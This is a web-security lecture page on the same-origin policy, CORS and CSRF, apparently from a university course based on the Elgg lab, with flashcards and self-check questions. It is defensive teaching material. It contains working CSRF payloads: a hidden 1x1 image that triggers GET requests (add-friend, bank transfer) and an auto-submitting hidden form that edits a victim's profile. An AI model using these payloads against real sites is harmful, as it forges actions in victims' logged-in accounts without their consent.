---
layout: default
title: "L9 · SOP, CORS & CSRF"
parent: Web Security
nav_order: 1
---

# L9 · Same-Origin Policy, CORS & CSRF
{: .no_toc }

What an origin is and what the browser forbids across origins, how CORS relaxes that, and why the browser's habit of attaching cookies to every request enables cross-site request forgery.
{: .fs-5 .fw-300 }

<details markdown="block">
  <summary>Table of contents</summary>
  {: .text-delta }
1. TOC
{:toc}
</details>

{: .objectives }
> - Decide whether two URLs share an **origin**, and what `document.domain` can and can't do.
> - Explain CORS: simple, preflighted, and credentialed requests.
> - Explain why cross-site requests carry cookies and why that enables **CSRF**.
> - Construct CSRF attacks against GET (via `<img>`) and POST (auto-submitted hidden form).
> - Evaluate the countermeasures: Referer header, SameSite cookies, secret tokens; and why SOP, CORS and HTTPS don't stop CSRF.

---

## Same-origin policy (SOP)

A **browser** security feature: scripts from one origin may not **read** data from another origin. Applies to iframes, Ajax/`fetch`, JavaScript DOM access.

{: .key }
> **Origin = scheme + host + port.** All three must match.

Compared with `http://normal-website.com/example/example.html`:

| URL | Same origin? |
|:--|:--|
| `http://normal-website.com/example2/` | Yes (path doesn't matter) |
| `https://normal-website.com/example/` | **No**: scheme (and port 80 → 443) |
| `http://en.normal-website.com/example/` | **No**: host |
| `http://www.normal-website.com/example/` | **No**: host |
| `http://normal-website.com:8080/example/` | **No**: port (old IE ignored the port) |

An iframe is like a mini browser: a page on `site-a` can embed `site-b` but its script cannot read the frame's content ("Blocked a frame with origin … from accessing a cross-origin frame").

### Relaxing with `document.domain` (deprecated)

- A page may set `document.domain` to a **superdomain of itself**, at most the base domain (`login.example.com` → `example.com`). It can't be set to `anydomain.com`.
- **Both** pages must set it, and scheme/port must still match.

| Page (document.domain) | Frame (document.domain) | Result |
|:--|:--|:--|
| `http://www.example.com` (example.com) | `http://login.example.com` (example.com) | Accessible |
| `http://www.example.com` (example.com) | `https://payment.example.com` (example.com) | Not accessible: scheme |
| `http://payment.example.com` (example.com) | `http://example.com` (not set) | Not accessible |
| `http://www.example.com` (example.com) | `http://www.example.com` (not set) | Not accessible: only one side set it |

## CORS: Cross-Origin Resource Sharing

A **server-controlled** relaxation of SOP using HTTP headers that tell the browser which other origins may read a response. (Cross-origin **writes** such as form submissions and **embedding** of images, CSS, fonts were always allowed.)

| Type | When | Flow |
|:--|:--|:--|
| **Simple** | GET/POST/HEAD with only safe headers and `Content-Type` ∈ {`application/x-www-form-urlencoded`, `multipart/form-data`, `text/plain`} | Browser sends `Origin: https://foo.example`; server replies `Access-Control-Allow-Origin: https://foo.example` (or `*`); otherwise the browser hides the response |
| **Preflight** | Anything else (other methods, custom headers, JSON) | Browser first sends **`OPTIONS`** with `Access-Control-Request-Method/Headers`; only if approved does it send the real request |
| **Credentialed** | Request carries cookies/HTTP auth | Server must answer `Access-Control-Allow-Credentials: true` (and a specific origin), else the response is ignored |

```mermaid
sequenceDiagram
  participant B as Browser (page from foo.example)
  participant S as bar.other
  B->>S: OPTIONS /resource<br/>Origin: foo.example<br/>Access-Control-Request-Method: PUT
  S-->>B: Access-Control-Allow-Origin: foo.example<br/>Access-Control-Allow-Methods: PUT
  B->>S: PUT /resource (actual request)
  S-->>B: data + Access-Control-Allow-Origin
```
<p class="figcap">A preflighted request: the browser asks permission with OPTIONS before sending the real request.</p>

## Cross-site requests and cookies

- **Same-site request:** a page from `example.com` sends a request to `example.com`. **Cross-site:** a page from elsewhere sends a request to `example.com` (e.g. a link, an `<img>`, a form).
- **Cookies** (session management, personalisation, tracking) are stored by the browser and **attached to every request to their site**, whichever page triggered it.
- So the server **cannot tell** a same-site request from a forged cross-site one. That is **CSRF**.

## Cross-Site Request Forgery

**Setup:** a target site, a victim with an **active session** (logged in), and an attacker's malicious page the victim visits.

```mermaid
sequenceDiagram
  participant V as Victim browser
  participant T as Target (bank32.com)
  participant M as Attacker page
  V->>T: log in
  T-->>V: session cookie
  V->>M: visit malicious page
  M-->>V: page with hidden img or auto-submitting form
  V->>T: forged request + session cookie (attached automatically)
  T-->>T: request looks legitimate: transfer done
```
<p class="figcap">The attacker never sees the cookie; the victim's browser sends it.</p>

### CSRF on GET

`http://www.bank32.com/transfer.php?to=3220&amount=500`: any tag that loads a URL triggers a GET.

```html
<img src="http://www.csrflabelgg.com/action/friends/add?friend=42" alt="image" width="1" height="1" />
```

Elgg lab: attacker Samy (GUID 42) captured the add-friend request from a test account (Charlie), then put this 1×1 image on his page and messaged Alice the link. When Alice opens it, Samy is in her friend list.

### CSRF on POST

The attacker's page builds a **hidden form** with JavaScript and submits it on load:

```html
<script>
function forge_post() {
  var fields = "<input type='hidden' name='description' value='Samy is my hero'>" +
               "<input type='hidden' name='accesslevel[description]' value='2'>" +
               "<input type='hidden' name='guid' value='39'>";
  var p = document.createElement("form");
  p.action = "http://www.csrflabelgg.com/action/profile/edit";
  p.innerHTML = fields;
  p.method = "post";
  document.body.appendChild(p);
  p.submit();
}
window.onload = function() { forge_post(); }
</script>
```

The victim's GUID (39) comes from her profile page source (`elgg.page_owner={"guid":39,...}`); `accesslevel=2` means public.

## Countermeasures

**Fundamental cause:** the server can't distinguish same-site from cross-site requests. The **browser** knows which page made the request, so it can help, or the server can help itself.

| Defence | Who helps | How | Weakness |
|:--|:--|:--|:--|
| **Referer header** | Browser | Server checks the request came from its own page | Leaks browsing history → often stripped; unreliable |
| **SameSite cookie** | Browser | Server sets `SameSite` on the cookie: **Strict** = never sent on cross-site requests; **Lax** = sent only on safe top-level navigations (e.g. clicking a link) | Needs browser support; Lax still allows top-level GETs |
| **Secret token** | Server | Server embeds a random per-user secret in each page/form; requests must return it | Must be unguessable and per user/session |

**Why secret tokens work:** a cross-site page **cannot read** the target's pages to learn the token, because **SOP** forbids it.

**Elgg's token:** hidden fields `__elgg_ts` (timestamp) and `__elgg_token` = **MD5**(site secret, timestamp, user session ID, random session string), also stored in JavaScript variables.

{: .exam }
> Three classic short answers from the slides:
> - **Can SOP/CORS prevent CSRF?** No. They stop the attacker **reading** cross-origin responses, but cross-site **requests** (forms, images) are still sent and still change server state.
> - **Does HTTPS prevent CSRF?** No. The forged request goes to the real server over a valid HTTPS connection.
> - **A Facebook page in an iframe on example.com sends a request to facebook.com. Cross-site?** No. The request comes from the Facebook page itself; example.com can't make the framed page send anything.

---

## Flashcards

{% include flashcards.html decks="l09" %}

## Check yourself

<details markdown="block">
<summary>1. Is https://shop.example.com:443/a the same origin as https://shop.example.com/b? As http://shop.example.com/a?</summary>

Yes (443 is the default HTTPS port; path doesn't matter). No (different scheme and port).
</details>

<details markdown="block">
<summary>2. Why can't the attacker just read the CSRF token from the victim's page with JavaScript?</summary>

The attacker's script runs in the attacker's origin; SOP prevents it from reading responses or DOM from the target's origin, so the token stays secret.
</details>

<details markdown="block">
<summary>3. Write the minimal HTML for a CSRF GET attack that transfers $500 to account 3220.</summary>

`<img src="http://www.bank32.com/transfer.php?to=3220&amount=500" width="1" height="1">`
</details>

<details markdown="block">
<summary>4. Which SameSite value stops a forged POST from an attacker's page, and why might Lax be chosen instead of Strict?</summary>

Both Strict and Lax stop a cross-site POST. Strict also drops the cookie when the user follows a link from another site (they appear logged out), so sites often choose Lax for usability.
</details>

<details markdown="block">
<summary>5. When is a CORS preflight sent?</summary>

When the cross-origin request isn't "simple": a method other than GET/POST/HEAD, non-standard headers, or a Content-Type outside the three allowed (e.g. application/json).
</details>
